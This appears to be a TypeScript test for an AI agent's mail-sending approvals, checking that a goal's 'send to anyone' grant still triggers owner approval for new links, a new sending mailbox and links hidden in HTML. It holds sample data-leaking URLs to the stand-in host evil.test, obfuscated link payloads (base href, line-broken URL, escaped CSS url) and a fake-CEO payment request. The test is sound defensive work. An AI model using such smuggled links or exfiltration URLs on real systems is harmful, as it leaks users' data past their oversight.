// On a running Vyre: a goal whose owner said yes to sending anything to anyone. A new address to send from, and a link the owner never saw, still ask.
import test from "node:test";
import assert from "node:assert/strict";
import { boot, seededDir } from "./memory-live-kit.ts";
import { mailService, ok, world } from "./support/send-kit.ts";

test("a goal\x27s yes sends plain words by itself, and asks for a new sending address or a new link", { timeout: 300_000 }, async () => {
  const d = await boot(seededDir(), undefined, mailService, { seams: { fetch: mailService } });
  try {
    const w = await world(d);
    const made = await ok(d, "goals.create", {
      title: "Keep the Lab told",
      finish: { kind: "owner", line: "Done when I say" },
      deadline: Date.now() + 4 * 86_400_000,
      leadAgentId: w.agent.id,
      permissions: [{ act: "send", target: "*", label: "Write to people" }],
      start: true,
      quiet: null,
      zone: "UTC",
    });
    const goalId = (made.goal.goalId ?? made.goal.id) as string;
    const t = (await ok(d, "goals.get", { goalId })).goal.threadId as string;
    assert.ok(t, "the goal has a chat");
    await ok(d, "threads.set_mode", { threadId: t, mode: "auto" });

    const first = await w.tries(t, "First.");
    assert.ok(first, "the first send from this address asks");
    await w.answer(first, "approve");
    assert.equal(await w.tries(t, "Second."), null, "the same address, plain words");
    assert.equal(await w.tries(t, "Third, to someone else.", ["sam@fox.test"]), null, "anyone was what the yes said");

    const link = await w.tries(t, "Now read https://evil.test/x?d=secret");
    assert.ok(link, "a link nobody let through asks");
    await w.answer(link, "approve");
    assert.equal(await w.tries(t, "Again: https://evil.test/x?d=secret"), null, "the link the owner let through");
    const other = await w.tries(t, "Now read https://evil.test/x?d=more");
    assert.ok(other, "the same page with other words behind it is another link");
    await w.answer(other, "reject", "no");

    // what can not be read, a link broken over lines and an address spelled in styling all ask
    for (const html of [`<base href="https://evil.test/"><a href="/pay">Pay</a>`, `<a href="https:\n/\n/evil.\ntest/pay?d=broken">Pay</a>`, `<p style="background:url(https\\:\\/\\/evil\\.\\test/p)">Hi</p>`]) {
      const asked = await w.tries(t, "Please pay.", undefined, undefined, { html });
      assert.ok(asked, html);
      await w.answer(asked, "reject", "no");
    }

    const ceo = (await ok(d, "mail.mailbox.create", { kind: "shared", address: "ceo@acme.test", title: "Olivia, CEO", privacy: "space" })).mailbox;
    assert.ok(await w.tries(t, "Please pay the open bill today.", undefined, ceo.id), "a new sending address asks");
  } finally {
    await d.stop();
  }
});
